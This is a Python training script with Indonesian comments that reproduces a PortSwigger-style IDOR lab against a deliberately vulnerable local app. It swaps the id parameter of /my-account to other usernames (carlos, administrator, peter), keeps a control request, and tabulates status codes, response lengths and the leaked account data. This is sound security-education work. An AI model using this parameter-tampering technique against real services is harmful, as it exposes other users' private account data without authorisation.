#!/usr/bin/env python3
"""
repeater_idor.py — Ronde 2 Lesson 07: IDOR lewat History -> Repeater.

Meniru lab PortSwigger "User ID controlled by request parameter"
(TANPA browser, TANPA Burp asli — Burp tidak tersedia di VM ini):
  1. Request GET /my-account?id=wiener ditangkap proxy.py ronde 1
     (lihat history.jsonl, entri #5) saat "login" sebagai wiener
     (Cookie lokal: session=wiener).
  2. Request itu "dikirim ke Repeater" (repeater.py, dengan --cookie).
  3. Di Repeater, lakukan iterasi manual terkontrol SATU perubahan per
     kiriman, dengan baseline + kontrol:
       #1  id=carlos        (pengguna lain yang diketahui di lab)
       #2  id=administrator (pengguna istimewa di lab)
       #3  id=peter         (id yang TIDAK ADA di lab)
       #4  id=wiener        (kontrol: kembali ke diri sendiri)
     Untuk tiap percobaan dicatat: status code, panjang respons, data
     yang tampil. Perbandingan berdampingan inilah bukti IDOR.

HANYA terhadap aplikasi lab lokal milik sendiri (127.0.0.1:18007).
Tidak ada request ke host lain.

Cara pakai (app.py harus jalan):
  python3 repeater_idor.py                 # jalankan 4 iterasi + tulis output
  python3 repeater_idor.py --tee repeater-idor-output.txt
"""
import argparse
import re
import sys
from repeater import send, apply_modify

BASE_PATH = "/my-account?id=wiener"
COOKIE = "session=wiener"  # "login" sebagai wiener (simulasi lokal)
HEADERS = {"Cookie": COOKIE}

# (label, modify) — satu perubahan per iterasi, seperti di Repeater.
ITERATIONS = [
    ("#1 id=carlos (pengguna lain)", "id=carlos"),
    ("#2 id=administrator (pengguna istimewa)", "id=administrator"),
    ("#3 id=peter (tidak ada di lab)", "id=peter"),
    ("#4 id=wiener (KONTROL — diri sendiri)", "id=wiener"),
]


def extract_data(body):
    """Ambil baris data yang tampil di halaman akun (atau pesan tidak ada)."""
    texts = re.findall(r"<p>(.*?)</p>", body, re.S)
    return " | ".join(t.strip() for t in texts)


def run():
    lines = []
    def out(s=""):
        print(s)
        lines.append(s)

    out("[repeater-idor] Ronde 2 — /my-account?id=wiener, Cookie: session=wiener")
    out("[repeater-idor] Baseline dikirim dulu tanpa perubahan, lalu 1 perubahan per iterasi.")
    out("")
    b_status, b_body = send(BASE_PATH, HEADERS)
    out("--- BASELINE ---")
    out(f"GET {BASE_PATH}   [Cookie: {COOKIE}]")
    out(f"-> {b_status} | panjang respons: {len(b_body)} karakter")
    out(f"   data tampil: {extract_data(b_body)}")
    out("")

    results = []
    for label, modify in ITERATIONS:
        mod_path = apply_modify(BASE_PATH, modify)
        status, body = send(mod_path, HEADERS)
        data = extract_data(body)
        results.append((label, mod_path, status, len(body), data))
        out(f"--- ITERASI {label} ---")
        out(f"GET {mod_path}   [Cookie: {COOKIE}]")
        out(f"-> {status} | panjang respons: {len(body)} karakter")
        out(f"   data tampil: {data}")
        same_as_baseline = (status, body) == (b_status, b_body)
        if same_as_baseline:
            verdict = "SAMA (kontrol terkonfirmasi)"
        elif status == 404:
            verdict = "BERBEDA — id tidak ada (404), bukan data pengguna lain"
        elif status == 200:
            verdict = "BERBEDA — data pengguna lain tampil!"
        else:
            verdict = f"BERBEDA — status {status}"
        out(f"   vs baseline: {verdict}")
        out("")

    out("=" * 70)
    out("TABEL PERBANDINGAN (status | panjang | data tampil)")
    out(f"{'percobaan':<42}{'status':<8}{'panjang':<9}data tampil")
    out("-" * 70)
    out(f"{'baseline id=wiener':<42}{b_status:<8}{len(b_body):<9}{extract_data(b_body)}")
    for label, path, status, length, data in results:
        short = label.split(" ", 1)[1] if " " in label else label
        out(f"{short:<42}{status:<8}{length:<9}{data}")
    out("-" * 70)
    leaked = [r for r in results if r[2] == 200 and r[1] != BASE_PATH]
    out(f"Kesimpulan: {len(leaked)} dari 3 id yang diubah mengembalikan 200 + data "
        f"pengguna lain meski sesi login tetap wiener "
        f"({', '.join(r[1].split('id=')[1] for r in leaked)}). "
        f"id yang tidak ada -> 404. Kontrol id=wiener -> identik dengan baseline.")
    out("Pola ini = IDOR (Insecure Direct Object Reference) di aplikasi lab lokal "
        "yang SENGAJA dibuat rentan: server percaya ?id= dan mengabaikan sesi.")
    return "\n".join(lines) + "\n"


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Repeater IDOR ronde 2 (lab lokal saja)")
    ap.add_argument("--tee", default="repeater-idor-output.txt",
                    help="file output (default: repeater-idor-output.txt)")
    args = ap.parse_args()
    text = run()
    with open(args.tee, "w") as f:
        f.write(text)
    print(f"[repeater-idor] Output juga ditulis ke {args.tee}")
